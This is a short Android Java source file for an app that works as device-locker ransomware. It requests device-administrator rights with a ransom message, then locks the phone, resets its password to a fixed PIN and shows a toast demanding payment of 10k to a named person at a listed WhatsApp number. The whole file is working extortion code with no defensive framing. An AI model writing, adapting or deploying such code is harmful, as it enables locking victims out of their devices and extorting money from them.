package com.hellobrother.demo;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.widget.Toast;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        ComponentName adminName = new ComponentName(this, KioskDeviceAdminReceiver.class);
        
        if (!dpm.isAdminActive(adminName)) {
            Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminName);
            intent.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Pay 10 k to 08129375198 whatsapp to unkock your device s.");
            startActivityForResult(intent, 1);
        } else {
            dpm.lockNow();
            dpm.resetPassword("3233", 0);
            Toast.makeText(this, "PAY 10K TO GILFORD (08129375198)", Toast.LENGTH_LONG).show();
        }
    }
}
